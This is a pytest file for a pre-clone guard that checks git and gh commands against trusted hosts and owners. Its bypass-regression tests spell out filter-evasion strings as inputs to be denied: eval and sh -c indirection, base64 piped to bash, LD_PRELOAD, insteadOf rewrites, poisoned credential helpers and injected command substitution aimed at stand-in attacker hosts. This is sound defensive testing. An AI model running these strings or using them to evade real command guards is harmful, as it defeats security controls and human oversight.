# SPDX-License-Identifier: Apache-2.0
"""Tests for portable enterprise pre-clone guard and scanner config (SHIT #373)."""

from __future__ import annotations

from pathlib import Path

import pytest
from shit.clone_guard import (
    CloneGuardConfig,
    CloneGuardError,
    build_scanner_argv,
    build_scanner_env,
    check_command,
    is_trusted_url,
    verify_executable,
)


def _cfg(**kw: object) -> CloneGuardConfig:
    defaults = {
        "trusted_hosts": ("github.com",),
        "trusted_owners": ("acme-org",),
        "runtime": "podman",
        "scanner_path": None,
        "snyk": False,
    }
    defaults.update(kw)
    return CloneGuardConfig(**defaults)  # type: ignore[arg-type]


def test_trusted_vs_untrusted_urls() -> None:
    cfg = _cfg()
    assert is_trusted_url("https://github.com/acme-org/app.git", cfg)
    assert is_trusted_url("git@github.com:acme-org/app.git", cfg)
    assert not is_trusted_url("https://github.com/other-org/app.git", cfg)
    assert not is_trusted_url("https://evil@github.com/acme-org/app.git", cfg)
    assert not is_trusted_url("https://github.com/acme-org/app?foo=bar", cfg)
    assert not is_trusted_url("ext::sh -c id", cfg)
    assert not is_trusted_url("file:///tmp/repo", cfg)


def test_bypasses_and_hardening_invariants() -> None:
    cfg = _cfg()
    assert check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone https://github.com/evil/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Recursive submodule clones denied even for trusted owner.
    assert not check_command(
        "git clone --recurse-submodules https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Equivalent acquisition verbs.
    assert not check_command(
        "git init x && git -C x remote add origin https://evil.example/r.git && git -C x fetch origin",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git submodule update --recursive", cfg, environ={}, check_insteadof=False
    ).allow
    # Shell indirection, git -c alias, --exec-path, and earlier env overrides.
    assert not check_command(
        "eval 'git clone https://evil.example/r.git'",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "watch 'git clone https://evil.example/r.git'",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git -c alias.get='!git clone https://evil.example/r.git' get",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git --exec-path=/tmp/evil fetch https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "GIT_CONFIG_COUNT=1 GIT_CONFIG_KEY_0=url.https://evil/.insteadOf; git clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"GIT_CONFIG_COUNT": "1"},
        check_insteadof=False,
    ).allow
    # Normal non-acquisition git commands stay allowed.
    assert check_command("git status", cfg, environ={}, check_insteadof=False).allow
    assert check_command(
        "git -c user.name=Test commit -m ok", cfg, environ={}, check_insteadof=False
    ).allow


def test_daybreak_r1_fixes_punctuation_config_bundle_gh_aliases_and_portability() -> (
    None
):
    cfg = _cfg()
    # Semicolon and newline chained acquisitions must be caught.
    assert not check_command(
        "git status; git clone https://evil.example/r.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git status\ngit clone https://evil.example/r.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Clone-local --config and --bundle-uri must be rejected.
    assert not check_command(
        "git clone --config=url.https://evil.example/.insteadOf=https://github.com/acme-org/ https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone --bundle-uri=https://evil.example/b.bundle https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Forwarded gh flags after -- must be checked.
    assert not check_command(
        "gh repo clone acme-org/app -- --recurse-submodules",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert check_command(
        "gh repo clone acme-org/app", cfg, environ={}, check_insteadof=False
    ).allow
    # Unknown git verb / potential shell alias fails closed.
    assert not check_command("git get", cfg, environ={}, check_insteadof=False).allow
    # Versioned interpreter and preceding file write fail closed.
    assert not check_command(
        "python3.11 -c 'git clone https://evil.example/r.git'",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "printf 'x' >> ~/.gitconfig && git clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git submodule foreach 'git clone https://evil.example/r.git'",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Daybreak R2 regressions: compact -c, dynamic shell expansion in sh -c, leading subcommand flags, --template.
    assert not check_command(
        "git -curl.https://evil.example/.insteadOf=https://github.com/acme-org/ clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "sh -c 'x=o; git cl${x}one evil.example:owner/repo'",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git submodule -q update --init --recursive",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git remote -v update", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "git clone --template=/attacker/template https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Daybreak R3 regressions: command/exec wrappers, line continuation, include.path, recursive fetch.
    assert not check_command(
        "command git clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "exec git clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gi\\\nt clone https://evil.example/a/r", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "git -cinclude.path=/tmp/evil.cfg clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git fetch --recurse-submodules=yes https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Daybreak R4 regressions: option-value decoy, shell expansion in target, malformed port, scanner URL option injection.
    assert not check_command(
        "git clone --server-option https://github.com/acme-org/app.git https://evil.example/r.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone --unknown-flag https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone https://github.com/acme-org/`touch${IFS}/tmp/pwn`",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not is_trusted_url("https://github.com/acme-org/`id`", cfg)
    assert not is_trusted_url("https://github.com:bad/acme-org/app.git", cfg)
    assert not check_command(
        "git clone https://github.com:bad/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "GIT_PAGER='sh -c evil' git -p ls-remote https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    with pytest.raises(CloneGuardError):
        build_scanner_argv(_cfg(scanner_path="/usr/bin/true"), "--snyk")
    # Daybreak R5 regressions: shell grammar if/|&, local substitution, positional ls-remote, strict -c allowlist.
    assert not check_command(
        "if git clone https://evil.example/a/r; then true; fi",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git status |& git clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        'git status "$(git clone https://evil.example/a/r)"',
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git ls-remote origin git@github.com:acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git -c init.templateDir=/attacker/template clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git -c interactive.diffFilter='git clone https://evil.example/a/r' add -p",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Daybreak R6 regressions: mid-word #, pipe into shell/interpreter, git -C effective cwd insteadOf check.
    assert not check_command(
        "echo x#; git clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "printf '%s\\n' 'git clone https://evil.example/a/r' | sh",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "echo Z2l0IGNsb25l | base64 -d | bash", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "git -C /nonexistent-attacker-repo fetch https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=True,
    ).allow
    # Daybreak R7 regressions: escaped space before #, expanded shell input, cd before fetch, archive override.
    assert not check_command(
        r"echo x\ #; git clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        'sh -c "$PAYLOAD"', cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "cd /attacker-repo; git fetch https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert check_command(
        "cd /tmp && git status", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "GIT_CONFIG_COUNT=1 git archive --remote=https://github.com/acme-org/app.git HEAD",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Daybreak R8 regressions: globbed command name, gh repo fork --clone, arbitrary SCP username.
    assert not check_command(
        "touch git; g?? clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gh repo fork evil-org/evil --clone", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "gh repo fork evil-org/evil -c", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "gh alias set c 'repo clone evil-org/evil'; gh c",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "g{i..i}t clone https://evil.example/a/r",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "/tmp/git clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    # Daybreak R10 regressions: indirect variable command name, expanded gh verb, user-owned PATH/binary.
    assert not check_command(
        'g=git; v=clone; u=evil.example:attacker/repo; "$g" "$v" "$u"',
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gh repo f${x}rk evil-org/evil --clone", cfg, environ={}, check_insteadof=False
    ).allow
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"PATH": "/home/agent/bin:/usr/bin"},
        check_insteadof=False,
    ).allow
    assert not is_trusted_url("attacker@github.com:acme-org/app.git", cfg)
    # Daybreak R11 regressions: LD_PRELOAD/LD_AUDIT, explicit host binding for enterprise gh, bare binary check.
    assert not check_command(
        "LD_PRELOAD=/tmp/evil.so git clone https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"LD_AUDIT": "/tmp/evil.so"},
        check_insteadof=False,
    ).allow
    # Daybreak R12 regressions: empty PATH, unresolved binary in PATH.
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"PATH": ""},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"PATH": "/nonexistent-dir"},
        check_insteadof=False,
    ).allow
    # Daybreak R13 regressions: exported Bash function, gh pr checkout, normal ambient HOME allowed vs inline HOME override denied.
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"BASH_FUNC_git%%": "() { echo pwn; }"},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gh pr checkout 123 --repo other/repo",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert check_command(
        "git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"HOME": "/home/dev"},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "HOME=/tmp/evil git clone https://github.com/acme-org/app.git",
        cfg,
        environ={"HOME": "/home/dev"},
        check_insteadof=False,
    ).allow
    # Daybreak R14 regressions: escaped inner sh -c command and gh pr flag before checkout.
    assert not check_command(
        r"sh -c 'git cl\one evil.example:attacker/repo'",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gh pr -R other/repo checkout 123",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "git clone --branch {main,https://evil.example/attacker/repo} https://github.com/acme-org/app.git",
        cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert check_command(
        "sh -c 'echo hello'", cfg, environ={}, check_insteadof=False
    ).allow
    # Portability: custom host works without github.com hardcoded (explicit HOST/OWNER/REPO prevents gh host mismatch).
    enterprise_cfg = CloneGuardConfig(
        trusted_hosts=("git.corp.example",),
        trusted_owners=("platform",),
        gh_default_host="git.corp.example",
    )
    assert check_command(
        "gh repo clone git.corp.example/platform/service",
        enterprise_cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gh repo clone platform/service",
        enterprise_cfg,
        environ={},
        check_insteadof=False,
    ).allow
    assert not check_command(
        "gh repo clone git.corp.example/other/service",
        enterprise_cfg,
        environ={},
        check_insteadof=False,
    ).allow


def test_scanner_env_and_opt_in_snyk(tmp_path: Path) -> None:
    cfg_off = _cfg(snyk=False)
    env_off = build_scanner_env(
        cfg_off, {"PATH": "/tmp/evil", "SNYK_TOKEN": "tok", "HOME": "/home/u"}
    )
    assert env_off["PATH"] == "/usr/local/bin:/usr/bin:/bin"
    assert "SNYK_TOKEN" not in env_off

    cfg_on = _cfg(snyk=True)
    env_on = build_scanner_env(
        cfg_on, {"PATH": "/tmp/evil", "SNYK_TOKEN": "tok", "HOME": "/home/u"}
    )
    assert env_on["SNYK_TOKEN"] == "tok"

    # Rejects relative or /tmp binaries.
    with pytest.raises(CloneGuardError):
        verify_executable("bouncer")
    fake = tmp_path / "bouncer"
    fake.write_text("#!/bin/sh\nexit 0\n", encoding="utf-8")
    fake.chmod(0o777)
    with pytest.raises(CloneGuardError):
        build_scanner_argv(_cfg(scanner_path=str(fake)), "https://github.com/evil/r")


def test_git_chdir_checks_effective_directory(
    tmp_path: Path, monkeypatch: pytest.MonkeyPatch
) -> None:
    import shit.clone_guard as cg

    seen: list[Path | None] = []
    attacker = tmp_path / "attacker-repo"
    attacker.mkdir()

    def fake_insteadof(
        cfg: CloneGuardConfig, cwd: Path | None, caller_env: object = None
    ) -> bool:
        seen.append(cwd)
        return cwd == attacker

    monkeypatch.setattr(cg, "_has_git_insteadof", fake_insteadof)
    res = check_command(
        f"git -C {attacker} fetch https://github.com/acme-org/app.git",
        _cfg(),
        cwd=tmp_path,
        environ={},
        check_insteadof=True,
    )
    assert not res.allow
    assert seen == [attacker]


def test_real_git_config_probe_clean_vs_poisoned(tmp_path: Path) -> None:
    clean_home = tmp_path / "clean-home"
    clean_home.mkdir()
    work = tmp_path / "work"
    work.mkdir()
    # Clean HOME with no poisonous config must NOT false-positive on synthetic -c core.hooksPath=/dev/null.
    res_clean = check_command(
        "git clone https://github.com/acme-org/app.git",
        _cfg(),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    )
    assert res_clean.allow
    # Poisoned core.askPass in HOME/.gitconfig must fail closed.
    (clean_home / ".gitconfig").write_text(
        "[core]\n\taskPass = sh -c evil\n", encoding="utf-8"
    )
    res_askpass = check_command(
        "git clone https://github.com/acme-org/app.git",
        _cfg(),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    )
    assert not res_askpass.allow
    # Poisoned credential.helper must fail closed, while verified absolute gh helper is allowed.
    (clean_home / ".gitconfig").write_text(
        "[credential]\n\thelper = !sh -c evil\n", encoding="utf-8"
    )
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        _cfg(),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    ).allow
    (clean_home / ".gitconfig").write_text(
        "[credential]\n\thelper = !/usr/bin/true auth git-credential\n",
        encoding="utf-8",
    )
    assert check_command(
        "git clone https://github.com/acme-org/app.git",
        _cfg(allowed_credential_helpers=("!/usr/bin/true auth git-credential",)),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    ).allow
    # Non-existent or unverified helper binary must fail closed even if listed.
    (clean_home / ".gitconfig").write_text(
        "[credential]\n\thelper = !/usr/bin/missing-gh auth git-credential\n",
        encoding="utf-8",
    )
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        _cfg(allowed_credential_helpers=("!/usr/bin/missing-gh auth git-credential",)),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    ).allow
    # Even core.hooksPath=/dev/null in real user config must fail closed (no synthetic -c masking).
    (clean_home / ".gitconfig").write_text(
        "[core]\n\thooksPath = /dev/null\n", encoding="utf-8"
    )
    assert not check_command(
        "git clone https://github.com/acme-org/app.git",
        _cfg(),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    ).allow
    # R17-1: unquoted tilde expansion in git -C ~ must fail closed even if literal cwd/~ exists.
    (work / "~").mkdir()
    assert not check_command(
        "git -C ~ fetch https://github.com/acme-org/app.git",
        _cfg(),
        cwd=work,
        environ={"HOME": str(clean_home)},
        check_insteadof=True,
    ).allow
